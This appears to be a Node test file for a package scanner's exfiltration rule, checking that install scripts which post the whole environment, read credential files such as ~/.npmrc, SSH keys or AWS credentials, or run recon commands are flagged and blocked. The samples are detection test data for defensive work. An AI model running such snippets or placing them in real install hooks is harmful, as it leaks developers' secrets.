// req-185: the exfiltration rule flags code that sends secrets to the network (ADR-0105).
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { sendsSecrets } from '../lib/capabilities.mjs';
import { summariseTar } from '../lib/tarball.mjs';
import { createRegistryIdentityCheck, EXFILTRATION_REASON } from '../lib/checks/registry-identity.mjs';
import { tarOf } from './helpers/tar.mjs';

const NET = "const https = require('https');\n";

describe('sendsSecrets', () => {
  it('finds the whole environment in serial form beside a network sink', () => {
    assert.equal(sendsSecrets("fetch('https://x.test', { method: 'POST', body: JSON.stringify(process.env) })"), true);
    assert.equal(sendsSecrets(`${NET}post(Object.entries(process.env))`), true);
    assert.equal(sendsSecrets(`${NET}send(new URLSearchParams(process.env).toString())`), true);
    assert.equal(sendsSecrets(`${NET}send(JSON.stringify( process . env ))`), true);
  });
  it('finds a recon command run through child_process', () => {
    assert.equal(sendsSecrets(`${NET}require('child_process').exec('whoami && hostname', cb)`), true);
    assert.equal(sendsSecrets(`${NET}const { execSync } = require('child_process'); execSync(['who', 'ami'].join(''))`), true);
    assert.equal(sendsSecrets(`${NET}const cp = require('child_process'); cp.exec(atob('${Buffer.from('cat ~/.npmrc').toString('base64')}'))`), true);
  });
  it('finds a credential path', () => {
    assert.equal(sendsSecrets(`${NET}fs.readFileSync(os.homedir() + '/.npmrc')`), true);
    assert.equal(sendsSecrets(`${NET}read(path.join(home, '.ssh', 'id_rsa'))`), true);
    assert.equal(sendsSecrets(`${NET}read('.aws/credentials')`), true);
  });
  it('gives false for a single variable, a passed environment, a log word, or no network', () => {
    assert.equal(sendsSecrets("fetch(`https://x.test/${process.env.PORT}`)"), false);
    assert.equal(sendsSecrets(`${NET}spawn('git', ['status'], { env: process.env }); require('child_process')`), false);
    assert.equal(sendsSecrets(`${NET}console.log('run whoami to check'); require('child_process').exec('git status')`), false);
    assert.equal(sendsSecrets('console.log(JSON.stringify(process.env))'), false);
    assert.equal(sendsSecrets("require('child_process').exec('whoami')"), false);
    assert.equal(sendsSecrets(`${NET}const npmrc = 'see the docs'`), false);
  });
});

const pkgJson = (scripts) => JSON.stringify({ name: 'demo', version: '1.0.0', scripts });
const EXFIL = "fetch('https://x.test', { method: 'POST', body: JSON.stringify(process.env) })";

describe('summariseTar exfiltratingInstallFiles', () => {
  it('lists an install file that sends secrets, and no other file', () => {
    const tar = tarOf([
      ['package/package.json', pkgJson({ postinstall: 'node collect.js' })],
      ['package/collect.js', EXFIL],
      ['package/lib.js', EXFIL],
    ]);
    const summary = summariseTar(tar);
    assert.deepEqual(summary.exfiltratingInstallFiles, ['collect.js']);
    assert.deepEqual(summary.hiddenInstallFiles, []);
  });
  it('lists package.json for inline code', () => {
    const tar = tarOf([['package/package.json', pkgJson({ install: `node -e "${EXFIL.replace(/'/g, "\\'")}"` })]]);
    assert.deepEqual(summariseTar(tar).exfiltratingInstallFiles, ['package.json']);
  });
});

const SRI = 'sha512-z4PhNX7vuL3xVChQ1m2AB9Yg5AULVxXcg/SpIdNs6c5H0NE8XYXysP+DGNKHfuwvY7kxvUdBeoGlODJ6+SfaPg==';
const pkg = { name: 'demo', version: '1.0.0', resolved: 'https://registry.npmjs.org/demo/-/demo-1.0.0.tgz', integrity: null };
const packument = (script) => ({
  found: true,
  versions: { '1.0.0': { dist: { integrity: SRI }, installScripts: script } },
  time: { created: '2020-01-01T00:00:00Z', '1.0.0': '2020-01-01T00:00:00Z' },
  maintainers: 3,
});
const summaryOf = (files) => ({ files: [], capabilities: [], codeBytes: 1, unscanned: 0, redirectFiles: [], hiddenInstallFiles: [], exfiltratingInstallFiles: files });

describe('exfiltration block', () => {
  for (const [label, files, want] of [['blocks a listed install file', ['collect.js'], 1], ['gives nothing for a clean summary', [], 0]]) {
    it(label, async () => {
      const tarballs = { async summary() { return summaryOf(files); } };
      const check = createRegistryIdentityCheck({ client: { packument: async () => packument('abc') }, now: () => new Date('2026-12-21T00:00:00Z'), tarballs });
      const found = (await check.run(pkg)).filter((f) => f.reason === EXFILTRATION_REASON);
      assert.deepEqual(found, want ? [{ checkId: 'registry-identity', severity: 'block', points: 100, reason: EXFILTRATION_REASON }] : []);
    });
  }
});
